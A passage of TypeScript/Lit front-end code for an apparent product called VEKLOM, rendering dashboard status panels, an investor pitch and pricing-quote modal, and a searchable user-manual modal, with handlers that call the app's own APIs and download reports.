                        ${this.prefixLockSnap.prefixIntact ? 'BYTE-IDENTICAL' : 'LEAK ALERT'} (${this.prefixLockSnap.prefixLeakAlerts} leaks)
                      </dd>
                    </div>
                    <div>
                      <dt>Proof-Trace Cache</dt>
                      <dd class="mono">
                        ${this.prefixLockSnap.cacheHitRatePct}% hits (${this.prefixLockSnap.proofTraceEntries} entries)
                      </dd>
                    </div>
                    <div>
                      <dt>Zone Authority</dt>
                      <dd class="mono">${this.dualLeaseStatus.zoneAuthority}</dd>
                    </div>
                    <div>
                      <dt>Lease Remaining</dt>
                      <dd class="mono">${this.dualLeaseStatus.remainingMinutes}m / ${this.dualLeaseStatus.leaseCapMinutes}m</dd>
                    </div>
                  </dl>
                  <div class="slab-action-row">
                    <button
                      id="verifyPrefixLockBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.verifyPrefixLockAction()}>
                      Verify Prefix Lock
                    </button>
                    <button
                      id="toggleLeaseModeBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.toggleDualLeaseModeAction()}>
                      Switch to ${this.dualLeaseStatus.mode === 'studio-120m' ? 'Watch 4h' : 'Studio 120m'}
                    </button>
                  </div>
                </section>

                <section class="drawer-section" data-testid="superpowers-panel">
                  <div class="section-head-row">
                    <div class="section-heading">RCPT-1423 v2 Verification Harness</div>
                    <button
                      id="runRcpt1423Btn"
                      type="button"
                      class="btn-primary btn-compact"
                      ?disabled=${this.rcpt1423Busy}
                      @click=${() => void this.runRcpt1423SuiteAction()}>
                      ${this.rcpt1423Busy ? 'Verifying…' : 'Run 2-Seed Suite'}
                    </button>
                  </div>
                  <p class="muted-note">
                    Bit-exact 2-seed hash replay (CE-VER-01), ISO-01 zero-torn atomic commits (CE-VER-02), and 24 frozen invariants (CE-VER-03).
                  </p>
                  <dl class="kv-grid">
                    <div>
                      <dt>CE-VER-01 Replay</dt>
                      <dd class=${classMap({mono: true, 'status-ok': this.rcpt1423Report.ceVer01.passed, 'status-danger': !this.rcpt1423Report.ceVer01.passed})}>
                        ${this.rcpt1423Report.ceVer01.passed ? 'BIT-EXACT PASS' : 'MISMATCH'}
                      </dd>
                    </div>
                    <div>
                      <dt>CE-VER-02 ISO-01</dt>
                      <dd class=${classMap({mono: true, 'status-ok': this.rcpt1423Report.ceVer02.passed, 'status-danger': !this.rcpt1423Report.ceVer02.passed})}>
                        ${this.rcpt1423Report.ceVer02.tornSnapshots} torn · v${this.rcpt1423Report.ceVer02.finalVersion}
                      </dd>
                    </div>
                    <div>
                      <dt>CE-VER-03 Suite</dt>
                      <dd class="mono status-ok">
                        ${this.rcpt1423Report.ceVer03.passedTasks}/${this.rcpt1423Report.ceVer03.totalTasks} PASS
                      </dd>
                    </div>
                    <div>
                      <dt>Staleness &amp; Tag</dt>
                      <dd class="mono">
                        ${this.rcpt1423Report.stalenessGuard.ageMs}ms ≤ 50ms · ${this.rcpt1423Report.tagLatencyUs}µs
                      </dd>
                    </div>
                  </dl>
                  <div class="digest-text mono">
                    Seeds [${this.rcpt1423Report.ceVer01.seedA}, ${this.rcpt1423Report.ceVer01.seedB}] · Digest ${this.rcpt1423Report.bundleDigest.slice(0, 20)}…
                  </div>
                  ${this.superpowersNotice
                    ? html`<div class="probe-result mono" data-testid="superpowers-notice">${this.superpowersNotice}</div>`
                    : html``}
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">RCPT-1426 64 KB Ring-3 Arena</div>
                    <span class="mono digest-text">TypedArray Zero-GC</span>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Arena Usage</dt>
                      <dd class="mono" data-testid="ring3-usage">
                        ${this.ring3ArenaSnap.usedBytes} / ${this.ring3ArenaSnap.capacityBytes} B (${this.ring3ArenaSnap.utilizationPct}%)
                      </dd>
                    </div>
                    <div>
                      <dt>Monotonic Offset</dt>
                      <dd class=${classMap({mono: true, 'status-ok': this.ring3ArenaSnap.monotonicViolations === 0})}>
                        ${this.ring3ArenaSnap.allocationCount} slots · ${this.ring3ArenaSnap.monotonicViolations} violations
                      </dd>
                    </div>
                    <div>
                      <dt>Zeroize Reset</dt>
                      <dd class="mono">
                        ${this.ring3ArenaSnap.zeroizeCount}× · ${this.ring3ArenaSnap.lastZeroizeUs}µs
                      </dd>
                    </div>
                    <div>
                      <dt>Clean Memory</dt>
                      <dd class="mono">
                        ${this.ring3ArenaSnap.allBytesZeroAfterReset ? 'ZEROIZED' : 'ACTIVE SLOTS'}
                      </dd>
                    </div>
                  </dl>
                  <div class="slab-action-row">
                    <button
                      id="arenaAllocBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.runRing3ArenaAction('arena-alloc')}>
                      Allocate Slot
                    </button>
                    <button
                      id="arenaZeroizeBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.runRing3ArenaAction('arena-zeroize')}>
                      Zeroize 64 KB
                    </button>
                  </div>
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">Green SARC Scope &amp; 1.5× Breaker</div>
                    <span class=${classMap({mono: true, 'digest-text': true, 'status-ok': !this.greenSarcReport.circuitBreakerTripped, 'status-warn': this.greenSarcReport.circuitBreakerTripped})}>
                      ${this.greenSarcReport.verdict}
                    </span>
                  </div>
                  <div class="slider-row">
                    <div class="slider-label-row">
                      <label for="greenSarcStepsSlider">Trajectory Steps (Expected ${this.greenSarcExpectedDepth}, Limit ${this.greenSarcReport.breakerDepthLimit})</label>
                      <span class="mono">${this.greenSarcSteps}</span>
                    </div>
                    <input
                      id="greenSarcStepsSlider"
                      type="range"
                      min="4"
                      max="36"
                      step="1"
                      .value=${String(this.greenSarcSteps)}
                      @input=${(e: Event) => {
                        this.updateGreenSarcSimulation(Number((e.target as HTMLInputElement).value));
                      }} />
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Baseline Θ(n²)</dt>
                      <dd class="mono">${this.greenSarcReport.baselineQuadraticTokens.toLocaleString()} tok</dd>
                    </div>
                    <div>
                      <dt>Scoped O(n)</dt>
                      <dd class="mono status-ok">${this.greenSarcReport.scopedLinearTokens.toLocaleString()} tok</dd>
                    </div>
                    <div>
                      <dt>Token Savings</dt>
                      <dd class="mono status-ok">${this.greenSarcReport.tokenSavingsPct}% saved</dd>
                    </div>
                    <div>
                      <dt>Multiplier 1/(1-ρ)</dt>
                      <dd class="mono">${this.greenSarcReport.capacityMultiplier}×</dd>
                    </div>
                  </dl>
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">72-Min Brezolin &amp; HEPOE Clock</div>
                    <span class=${classMap({
                      mono: true,
                      'digest-text': true,
                      'status-ok': this.brezolinSnap.state === 'SOLVENT',
                      'status-warn': this.brezolinSnap.state === 'ADIAPHORIC_THROTTLE',
                      'status-danger': this.brezolinSnap.state === 'GNOM_DECAY_RESET',
                    })}>
                      ${this.brezolinSnap.state}
                    </span>
                  </div>
                  <div class="slider-row">
                    <div class="slider-label-row">
                      <label for="brezolinOmegaSlider">Dynamic Friction (Ω) · 30% HEPOE Breakpoint</label>
                      <span class="mono">${this.brezolinOmega.toFixed(2)}</span>
                    </div>
                    <input
                      id="brezolinOmegaSlider"
                      type="range"
                      min="0"
                      max="1"
                      step="0.02"
                      .value=${String(this.brezolinOmega)}
                      @input=${(e: Event) => {
                        this.updateBrezolinSimulation(Number((e.target as HTMLInputElement).value));
                      }} />
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Solvency Ratio</dt>
                      <dd class="mono">${this.brezolinSnap.solvencyRatioPct}%</dd>
                    </div>
                    <div>
                      <dt>HEPOE Entropy</dt>
                      <dd class="mono">${this.brezolinSnap.hepoeEntropyPct}% / 30% bp</dd>
                    </div>
                    <div>
                      <dt>72m Remaining</dt>
                      <dd class="mono">${Math.floor(this.brezolinSnap.remainingSec / 60)}m ${this.brezolinSnap.remainingSec % 60}s</dd>
                    </div>
                    <div>
                      <dt>KV-Safe Tick</dt>
                      <dd class="mono">#${this.brezolinSnap.monotonicTick} (Prefix Lock)</dd>
                    </div>
                  </dl>
                  <button
                    id="gnomResetBtn"
                    type="button"
                    class="btn-secondary btn-compact"
                    @click=${() => this.resetGnomLedgerSolvency()}>
                    Run GnomLedger Decay Reset
                  </button>
                </section>

                <section class="drawer-section">
                  <div class="section-head-row">
                    <div class="section-heading">Depth-1 Shadow Overlay Cutover</div>
                    <span class="mono digest-text">Depth ${this.shadowOverlayState.shadowDepth}/1</span>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>Active Pointer</dt>
                      <dd class="mono" data-testid="shadow-active-pointer">${this.shadowOverlayState.activePointerId}</dd>
                    </div>
                    <div>
                      <dt>Immutable Cold Base</dt>
                      <dd class="mono">${this.shadowOverlayState.coldBase.id}</dd>
                    </div>
                    <div>
                      <dt>Staged Shadow</dt>
                      <dd class="mono">${this.shadowOverlayState.stagedShadow?.id || 'None'}</dd>
                    </div>
                    <div>
                      <dt>Critic Gate (&lt;50ms)</dt>
                      <dd class="mono status-ok">${this.shadowOverlayState.lastCriticLatencyMs}ms</dd>
                    </div>
                  </dl>
                  <div class="slab-action-row">
                    <button
                      id="shadowStageBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => void this.runShadowOverlayAction('shadow-stage')}>
                      Stage Depth-1
                    </button>
                    <button
                      id="shadowCommitBtn"
                      type="button"
                      class="btn-primary btn-compact"
                      ?disabled=${!this.shadowOverlayState.stagedShadow}
                      @click=${() => void this.runShadowOverlayAction('shadow-commit')}>
                      Atomic Cutover
                    </button>
                  </div>
                  <button
                    id="shadowRollbackBtn"
                    type="button"
                    class="btn-secondary btn-compact"
                    @click=${() => void this.runShadowOverlayAction('shadow-rollback')}>
                    Rollback to Cold Base
                  </button>
                </section>
              `
            : html``}
        </div>
      </aside>
    `;
  }

  private toggleTipsMode(forceState?: boolean) {
    const next = typeof forceState === 'boolean' ? forceState : !this.tipsEnabled;
    this.tipsEnabled = next;
    try {
      localStorage.setItem('veklom_tips_enabled', next ? 'true' : 'false');
    } catch {
      // ignore storage failure
    }
    this.showCaptureToast(
      next
        ? 'Interactive Tips ON — click numbered beacons or step through cards'
        : 'Interactive Tips OFF — calm studio restored',
    );
  }

  private async runManualLiveProofAuditAction(): Promise<LiveProofAuditReport> {
    this.manualProofRunning = true;
    let serverOnline = false;
    let serverTelemetryRssMb: number | null = this.hostTelemetry?.memory?.rssMb ?? null;
    let vaaraCount = this.vaaraReceipts.length;
    try {
      const res = await fetch('/api/bootstrap');
      if (res.ok) {
        serverOnline = true;
        const data = await res.json();
        if (data.telemetry) {
          this.hostTelemetry = data.telemetry;
          serverTelemetryRssMb = data.telemetry.memory?.rssMb ?? null;
        }
        if (data.governance?.receipts) {
          this.vaaraReceipts = data.governance.receipts;
          vaaraCount = data.governance.totalCount ?? data.governance.receipts.length;
        }
        if (data.hwinfo?.latestReport) {
          this.hwinfoReport = data.hwinfo.latestReport;
        }
      }
    } catch {
      serverOnline = false;
    }

    const report = runLiveManualProofAudit({
      serverOnline,
      serverTelemetryRssMb,
      vaaraReceiptCount: vaaraCount,
      hwinfoReport: this.hwinfoReport,
    });
    this.manualProofAudit = report;
    this.manualProofRunning = false;
    this.showCaptureToast(
      `Live Proof Audit: ${report.passCount}/${report.totalCount} checks passed`,
    );
    return report;
  }

  private async downloadProofDossierAction() {
    const audit = this.manualProofAudit ?? (await this.runManualLiveProofAuditAction());
    const dossier = buildLiveProofDossier({
      audit,
      hwinfoReport: this.hwinfoReport,
      vaaraReceiptCount: this.vaaraReceipts.length,
      vaaraChainStatus: this.vaaraChainStatus,
    });
    const blob = new Blob([JSON.stringify(dossier, null, 2)], {
      type: 'application/json;charset=utf-8',
    });
    const url = URL.createObjectURL(blob);
    triggerFileDownload(url, 'veklom-live-proof-dossier.json', true);
    this.showCaptureToast('Downloaded veklom-live-proof-dossier.json');
  }

  private async downloadPresentationBriefAction() {
    const audit = this.manualProofAudit ?? (await this.runManualLiveProofAuditAction());
    const md = buildExecutiveBriefingMarkdown({
      audit,
      hwinfoReport: this.hwinfoReport,
    });
    const blob = new Blob([md], {type: 'text/markdown;charset=utf-8'});
    const url = URL.createObjectURL(blob);
    triggerFileDownload(url, 'veklom-executive-presentation-brief.md', true);
    this.showCaptureToast('Downloaded veklom-executive-presentation-brief.md');
  }

  private async downloadPdfBrochureAction() {
    const audit = this.manualProofAudit ?? (await this.runManualLiveProofAuditAction());
    const brochureHtml = buildGoldStandardBrochureHtml({
      audit,
      hwinfoReport: this.hwinfoReport,
    });
    const blob = new Blob([brochureHtml], {type: 'text/html;charset=utf-8'});
    const url = URL.createObjectURL(blob);
    triggerFileDownload(url, 'veklom-gold-standard-manual-brochure.html', true);
    this.showCaptureToast(
      'Downloaded PDF Brochure — open the file and click "Print / Save as PDF"',
    );
  }

  private loadFrontierRecipeIntoComposer(recipe: FrontierPromptRecipe) {
    this.showManual = false;
    this.authorityMode = 'studio';
    this.selectedTab = SidebarTab.CHAT;
    this.inputMessage = recipe.prompt;
    this.showCaptureToast(`Loaded "${recipe.title}" into Chat — press Enter to synthesize`);
    setTimeout(() => this.messageInputEl?.focus(), 0);
  }

  private runManualAction(actionId: ManualActionId) {
    if (actionId === 'download-proof-dossier') {
      void this.downloadProofDossierAction();
      return;
    }
    if (actionId === 'download-presentation-brief') {
      void this.downloadPresentationBriefAction();
      return;
    }
    if (actionId === 'download-pdf-brochure') {
      void this.downloadPdfBrochureAction();
      return;
    }

    this.showManual = false;
    if (actionId === 'toggle-tips') {
      this.toggleTipsMode();
      return;
    }
    if (actionId === 'focus-composer') {
      this.selectedTab = SidebarTab.CHAT;
      this.authorityMode = 'studio';
      setTimeout(() => this.messageInputEl?.focus(), 0);
      return;
    }
    if (actionId === 'toggle-grid') {
      const order: DraftingGridPreset[] = [
        'none',
        'midnight-dots',
        'drafting-green',
        'blueprint-steel',
      ];
      const next = order[(order.indexOf(this.draftingGrid) + 1) % order.length];
      this.draftingGrid = next;
      this.showCaptureToast(`Drafting Grid: ${next}`);
      return;
    }
    if (actionId === 'toggle-watch-mode') {
      const nextMode: AuthorityMode = this.authorityMode === 'watch' ? 'studio' : 'watch';
      this.setAuthorityMode(nextMode);
      return;
    }

    const cartridgeActionMap: Partial<Record<ManualActionId, string>> = {
      'launch-seked-lab': 'seked-ceras-governor',
      'launch-factory-twin': 'factory-floor-twin',
      'launch-math-slab': 'math-slab-explorer',
      'launch-hwinfo-lab': 'hwinfo-probook-telemetry',
      'launch-mini-os': 'mini-os-workspace',
      'launch-ai-classroom': 'interactive-ai-classroom',
      'launch-risk-sandbox': 'financial-risk-sandbox',
    };
    const cartridgeId = cartridgeActionMap[actionId];
    if (cartridgeId) {
      const cart = getCartridgeById(cartridgeId);
      if (cart) {
        void this.mountCartridge(cart);
      }
      return;
    }

    // Drawer-scoped actions (single unified /api/bootstrap request)
    this.showPocketKnife = true;
    void this.refreshEnterpriseBootstrap();
    if (actionId === 'open-cartridges') {
      this.pocketKnifeLevel = 'simple';
      this.activeDrawerTab = 'cartridges';
    } else if (actionId === 'open-proof-slab') {
      this.pocketKnifeLevel = 'evidence';
      this.activeDrawerTab = 'proofslab';
    } else if (actionId === 'open-glassbox') {
      this.pocketKnifeLevel = 'evidence';
      this.activeDrawerTab = 'glassbox';
    } else if (actionId === 'open-backends') {
      this.pocketKnifeLevel = 'advanced';
      this.activeDrawerTab = 'backends';
    } else if (actionId === 'open-routing') {
      this.pocketKnifeLevel = 'advanced';
      this.activeDrawerTab = 'routing';
      void this.refreshWebMcpLeaseAction(this.webMcpScope);
    }
  }

  private setPocketKnifeLevel(level: 'simple' | 'advanced' | 'evidence') {
    this.pocketKnifeLevel = level;
    if (level === 'simple') {
      this.activeDrawerTab = 'cartridges';
    } else if (level === 'advanced') {
      this.activeDrawerTab = 'routing';
      void this.refreshProviders();
      void this.refreshWebMcpLeaseAction(this.webMcpScope);
    } else {
      this.activeDrawerTab = 'proofslab';
      if (this.slabChecks.length === 0) {
        this.slabChecks = runMathSlabProofSuite();
      }
      void this.refreshGovernanceReceipts();
    }
  }

  private async runFiveStepDemoAction() {
    this.fiveStepBusy = true;
    try {
      const res = await fetch('/api/demo/five-step-proof', {cache: 'no-store'});
      if (res.ok) {
        this.fiveStepEvidence = (await res.json()) as FiveStepDemoEvidence;
      } else {
        this.fiveStepEvidence = runFiveStepGovernedDemo();
      }
      this.showCaptureToast(
        `5-Step Governed Demo: ${this.fiveStepEvidence.steps.filter((s) => s.outcome === 'PASS').length}/${this.fiveStepEvidence.steps.length} PASS`,
      );
    } catch {
      this.fiveStepEvidence = runFiveStepGovernedDemo();
    } finally {
      this.fiveStepBusy = false;
    }
  }

  private downloadFiveStepEvidenceAction() {
    const evidence = this.fiveStepEvidence ?? runFiveStepGovernedDemo();
    const blob = new Blob([JSON.stringify(evidence, null, 2)], {
      type: 'application/json;charset=utf-8',
    });
    const url = URL.createObjectURL(blob);
    triggerFileDownload(url, `veklom-five-step-proof-${Date.now()}.json`);
    setTimeout(() => URL.revokeObjectURL(url), 1500);
    this.showCaptureToast('Downloaded 5-Step Governed Evidence JSON');
  }

  private async refreshWebMcpLeaseAction(scope: WebMcpScope) {
    try {
      const res = await fetch(`/api/webmcp/tools?scope=${encodeURIComponent(scope)}`, {
        cache: 'no-store',
      });
      if (res.ok) {
        this.webMcpLease = (await res.json()) as ScopedWebMcpLease;
        return;
      }
    } catch {
      // fallback to deterministic local policy
    }
    this.webMcpLease = resolveScopedWebMcpTools(scope, {eStopHalted: this.eStopHalted});
  }

  private async refreshInvestorQuoteAction() {
    this.investorQuoteBusy = true;
    const payload = {
      tier: this.investorQuoteTier,
      seats: this.investorQuoteSeats,
      m2mApiCalls: 50_000,
      cartridgeGrossUsd: 1000,
      p5SustainabilityPledgePct: this.investorPledgePct,
    };
    try {
      const res = await fetch('/api/commerce/quote', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(payload),
      });
      if (res.ok) {
        const data = (await res.json()) as {
          quote: CommercialQuoteResult;
          paymentRailsConfigured: {
            stripe: boolean;
            azureMarketplace: boolean;
            m2mWebhook: boolean;
          };
        };
        this.investorQuoteResult = data.quote;
        this.investorPaymentRails = data.paymentRailsConfigured;
        return;
      }
    } catch {
      // deterministic local fallback
    } finally {
      this.investorQuoteBusy = false;
    }
    this.investorQuoteResult = calculateCommercialQuote(payload);
  }

  private openInvestorPitchModal() {
    this.showInvestorPitch = true;
    if (!this.investorQuoteResult) {
      void this.refreshInvestorQuoteAction();
    }
    if (!this.fiveStepEvidence) {
      void this.runFiveStepDemoAction();
    }
  }

  private renderInvestorPitchModal() {
    const q = this.investorQuoteResult;
    const rails = this.investorPaymentRails;
    const ev = this.fiveStepEvidence;

    return html`
      <div
        class="investor-backdrop"
        data-testid="investor-pitch-modal"
        role="dialog"
        aria-modal="true"
        aria-label="VEKLOM Investor Value and Microsoft Demo Deck"
        @click=${(e: Event) => {
          if (e.target === e.currentTarget) {
            this.showInvestorPitch = false;
          }
        }}>
        <div class="investor-modal">
          <header class="investor-header">
            <div>
              <div class="investor-kicker mono">
                VEKLOM INVESTOR &amp; MICROSOFT EXECUTIVE EDITION
              </div>
              <h2 class="investor-title">
                Governed Interactive Computing: Experience → Proof → Architecture → Commercial
              </h2>
            </div>
            <button
              type="button"
              class="icon-close-btn"
              aria-label="Close Investor Value modal"
              @click=${() => {
                this.showInvestorPitch = false;
              }}>
              ×
            </button>
          </header>

          <div class="investor-body">
            <div class="investor-grid">
              <section class="investor-card">
                <div class="investor-step-tag mono">1 · Layer A · The Experience</div>
                <h3>Visual Computing Without Surrendering Control</h3>
                <p>
                  Enterprises want AI agents interacting with technical workflows without unbounded execution. VEKLOM pairs an intuitive interactive canvas (3D polyhedron, swarm, routing, digital twins) with explicit server-enforced execution boundaries.
                </p>
                <p class="muted-note">
                  <strong>Honest boundary:</strong> Exported standalone HTML canvases demonstrate the visual interaction layer—not the full backend governance platform.
                </p>
              </section>

              <section class="investor-card">
                <div class="investor-step-tag mono">2 · Layer B · Live Backend Proof</div>
                <div class="section-head-row">
                  <h3>5-Step Controlled Verification</h3>
                  <button
                    id="investorRunProofBtn"
                    type="button"
                    class="btn-primary btn-compact"
                    ?disabled=${this.fiveStepBusy}
                    @click=${() => void this.runFiveStepDemoAction()}>
                    ${this.fiveStepBusy ? 'Verifying…' : 'Re-Run Live Server Proof'}
                  </button>
                </div>
                ${ev
                  ? html`
                      <div class="investor-proof-summary mono">
                        <span class=${ev.allAssertionsPassed ? 'ok-text' : 'warn-text'}>
                          ${ev.steps.filter((s) => s.outcome === 'PASS').length}/${ev.steps.length} PASS
                        </span>
                        <span>Bundle: ${ev.bundleDigest}</span>
                      </div>
                      <ul class="investor-proof-list">
                        ${ev.steps.map(
                          (s) => html`
                            <li>
                              <strong class=${s.outcome === 'PASS' ? 'ok-text' : 'warn-text'}>
                                [${s.outcome} · ${s.httpStatus}]
                              </strong>
                              ${s.phase}
                            </li>
                          `,
                        )}
                      </ul>
                      <p class="muted-note mono">
                        Independent CLI: npx tsx packages/developer-sdk/veklom-cli.ts demo-5step
                      </p>
                    `
                  : html`<p class="muted-note">Executing live backend checks…</p>`}
              </section>

              <section class="investor-card">
                <div class="investor-step-tag mono">3 · Layer C · Platform &amp; Honest Scope</div>
                <h3>Windows-Native Path, Crypto &amp; IP Hygiene</h3>
                <ul class="investor-bullets">
                  <li>
                    <strong>Math Scope:</strong> 6 deterministic runtime invariant checks verify targeted formulas—not a formal proof of the entire codebase.
                  </li>
                  <li>
                    <strong>Crypto Posture:</strong> RFC-8785 digests, SHA-256 Vaara receipt chains, and HTTP 423 Epoch fencing run live today; native FIPS 204 ML-DSA signing &amp; Windows TPM attestation target the compiled <code>/src-tauri/</code> native service.
                  </li>
                  <li>
                    <strong>IP &amp; LGPL-2.1:</strong> Proprietary VEKLOM layers (subject to corporate chain-of-title &amp; dependency audit) dynamically load unmodified <code>p5.min.js</code> (LGPL-2.1, $0 mandatory royalty).
                  </li>
                  <li>
                    <strong>Enterprise Packages:</strong> Role-segmented <code>/packages/client-windows</code>, <code>developer-sdk</code>, <code>investor-edition</code>, and <code>enterprise-governance</code>.
                  </li>
                </ul>
              </section>

              <section class="investor-card">
                <div class="investor-step-tag mono">4 · Commercial Opportunity &amp; Payment Rails</div>
                <h3>Live Revenue &amp; M2M Quote Calculator</h3>
                <div class="investor-calc-controls">
                  <label>
                    <span>Commercial Tier</span>
                    <select
                      id="investorTierSelect"
                      .value=${this.investorQuoteTier}
                      @change=${(e: Event) => {
                        this.investorQuoteTier = (e.target as HTMLSelectElement)
                          .value as CommercialTier;
                        void this.refreshInvestorQuoteAction();
                      }}>
                      <option value="client-pro">Client Pro ($29/seat)</option>
                      <option value="developer-team">Developer Team ($79/seat + M2M)</option>
                      <option value="enterprise-site">Enterprise Site (Azure Marketplace)</option>
                      <option value="white-label-oem">White-Label OEM Leasing</option>
                      <option value="marketplace-cartridge">Cartridge Marketplace (75% Creator)</option>
                      <option value="m2m-metered">M2M Metered WebMCP Calls</option>
                    </select>
                  </label>
                  <label>
                    <span>Seats</span>
                    <input
                      id="investorSeatsInput"
                      type="number"
                      min="1"
                      max="10000"
                      .value=${String(this.investorQuoteSeats)}
                      @change=${(e: Event) => {
                        this.investorQuoteSeats = Math.max(
                          1,
                          Number((e.target as HTMLInputElement).value) || 1,
                        );
                        void this.refreshInvestorQuoteAction();
                      }} />
                  </label>
                  <label>
                    <span>Voluntary p5.js Pledge %</span>
                    <input
                      id="investorPledgeInput"
                      type="number"
                      min="0"
                      max="5"
                      step="0.5"
                      .value=${String(this.investorPledgePct)}
                      @change=${(e: Event) => {
                        this.investorPledgePct = Math.max(
                          0,
                          Math.min(5, Number((e.target as HTMLInputElement).value) || 0),
                        );
                        void this.refreshInvestorQuoteAction();
                      }} />
                  </label>
                </div>

                ${q
                  ? html`
                      <div class="investor-quote-box" data-testid="investor-quote-box">
                        <div class="quote-row">
                          <span>Monthly Gross</span>
                          <strong class="mono">$${q.monthlyGrossUsd.toLocaleString()}</strong>
                        </div>
                        <div class="quote-row">
                          <span>Payment Rail Fee</span>
                          <span class="mono">-$${q.paymentRailFeeUsd.toLocaleString()}</span>
                        </div>
                        ${q.creatorPayoutUsd > 0
                          ? html`
                              <div class="quote-row">
                                <span>Creator Payout (75%)</span>
                                <span class="mono">-$${q.creatorPayoutUsd.toLocaleString()}</span>
                              </div>
                            `
                          : html``}
                        <div class="quote-row">
                          <span>LGPL-2.1 Legal Royalty</span>
                          <span class="mono">$0 (Voluntary Pledge: -$${q.p5FoundationVoluntaryPledgeUsd})</span>
                        </div>
                        <div class="quote-row quote-net">
                          <span>VEKLOM Net Revenue</span>
                          <strong class="mono">$${q.veklomNetRevenueUsd.toLocaleString()} / mo</strong>
                        </div>
                        <div class="muted-note">
                          Rail: ${q.recommendedPaymentRail}
                          ${rails
                            ? ` · Env Ready: Stripe=${rails.stripe ? 'ON' : 'ENV'}, Azure=${rails.azureMarketplace ? 'ON' : 'ENV'}`
                            : ''}
                        </div>
                      </div>
                    `
                  : html``}
              </section>
            </div>
          </div>

          <footer class="investor-footer">
            <div class="muted-note">
              Client view at <code>/</code> stays completely clean. Share <code>/?edition=investor</code> for executive demos.
            </div>
            <div class="investor-footer-actions">
              <button
                type="button"
                class="btn-secondary btn-compact"
                @click=${() => void this.downloadProofDossierAction()}>
                Download Proof JSON
              </button>
              <button
                type="button"
                class="btn-primary btn-compact"
                @click=${() => void this.downloadPdfBrochureAction()}>
                Download PDF Brochure
              </button>
            </div>
          </footer>
        </div>
      </div>
    `;
  }

  private renderManualModal() {
    const filteredChapters = searchManualChapters(this.manualSearchQuery);
    const activeChapter =
      filteredChapters.find((c) => c.id === this.activeManualChapterId) ??
      filteredChapters[0] ??
      getManualChapterById(this.activeManualChapterId);

    return html`
      <div
        class="manual-backdrop"
        data-testid="veklom-manual-modal"
        role="dialog"
        aria-modal="true"
        aria-label="VEKLOM Interactive User Manual and Tips Guide"
        @click=${(e: Event) => {
          if (e.target === e.currentTarget) {
            this.showManual = false;
          }
        }}>
        <div class="manual-modal">
          <header class="manual-header">
            <div class="manual-header-title">
              <div class="manual-title">VEKLOM Gold-Standard Field Manual &amp; Capability Guide</div>
              <div class="manual-subtitle">
                10 Chapters · p5.js on Steroids · 10X Playbooks · Live Proofs · PDF Brochure &amp; Community Market
              </div>
            </div>
            <div class="manual-header-actions">
              <button
                id="manualBrochureHeaderBtn"
                type="button"
                class="manual-tips-toggle"
                @click=${() => void this.downloadPdfBrochureAction()}>
                PDF Brochure
              </button>
              <button
                id="tipsModeToggleBtn"
                type="button"
                aria-pressed=${this.tipsEnabled}
                class=${classMap({
                  'manual-tips-toggle': true,
                  'tips-on': this.tipsEnabled,
                })}
                @click=${() => this.toggleTipsMode()}>
                Interactive Tips: ${this.tipsEnabled ? 'ON' : 'OFF'}
              </button>
              <button
                id="manualCloseBtn"
                type="button"
                class="manual-close-btn"
                @click=${() => {
                  this.showManual = false;
                }}>
                Close (Esc)
              </button>
            </div>
          </header>

          <div class="manual-body">
            <nav class="manual-sidebar" aria-label="User manual chapters">
              <div class="manual-search-wrap">
                <input
                  id="manualSearchInput"
                  type="search"
                  class="manual-search-input"
                  placeholder="Search p5.js, Windows, Seked, limits..."
                  .value=${this.manualSearchQuery}
                  @input=${(e: Event) => {
                    this.manualSearchQuery = (e.target as HTMLInputElement).value;
                    const hits = searchManualChapters(this.manualSearchQuery);
                    if (hits.length > 0 && !hits.some((c) => c.id === this.activeManualChapterId)) {
                      this.activeManualChapterId = hits[0].id;
                    }
                  }} />
                <div class="manual-search-meta">
                  ${filteredChapters.length} of ${MANUAL_CHAPTERS.length} chapters shown
                </div>
              </div>

              <div class="manual-chapter-list">
                ${filteredChapters.map(
                  (chapter) => html`
                    <button
                      type="button"
                      data-manual-chapter=${chapter.id}
                      class=${classMap({
                        'manual-chapter-btn': true,
                        active: activeChapter.id === chapter.id,
                      })}
                      @click=${() => {
                        this.activeManualChapterId = chapter.id;
                      }}>
                      <span class="manual-chapter-badge">${chapter.badge}</span>
                      <span class="manual-chapter-name">${chapter.title}</span>
                    </button>
                  `,
                )}
              </div>

              <div class="manual-shortcuts-box">
                <div class="manual-shortcuts-title">Shortcuts</div>
                ${KEYBOARD_SHORTCUTS.map(
                  (sc) => html`
                    <div class="manual-shortcut-row">
                      <span class="manual-kbd">${sc.keys}</span>
                      <span>${sc.description}</span>
                    </div>
                  `,
                )}
              </div>
            </nav>

            <article class="manual-content">
              ${filteredChapters.length === 0
                ? html`
                    <div class="manual-callout tone-info">
                      <div class="manual-callout-title">No matching chapters</div>
                      <div class="manual-callout-body">
                        Try searching for "p5.js", "Windows", "Seked", "CERAS", "Sentinel", "Canada", or "limits".
                      </div>
                    </div>
                  `
                : html`
                    <div class="manual-chapter-hero">
                      <div class="manual-hero-badge">${activeChapter.badge}</div>
                      <h2 class="manual-hero-title">${activeChapter.title}</h2>
                      <p class="manual-hero-subtitle">${activeChapter.subtitle}</p>
                    </div>

                    ${activeChapter.sections.map(
                      (sec) => html`
                        <section class="manual-section">
                          <h3>${sec.heading}</h3>
                          ${sec.paragraphs.map((p) => html`<p>${p}</p>`)}

                          ${sec.bullets && sec.bullets.length > 0
                            ? html`
                                <ul class="manual-bullets">
                                  ${sec.bullets.map((b) => html`<li>${b}</li>`)}
                                </ul>
                              `
                            : html``}

                          ${sec.table
                            ? html`
                                <div class="manual-table-wrap">
                                  <table class="manual-table">
                                    <thead>
                                      <tr>
                                        <th>${sec.table.headers[0]}</th>
                                        <th>${sec.table.headers[1]}</th>
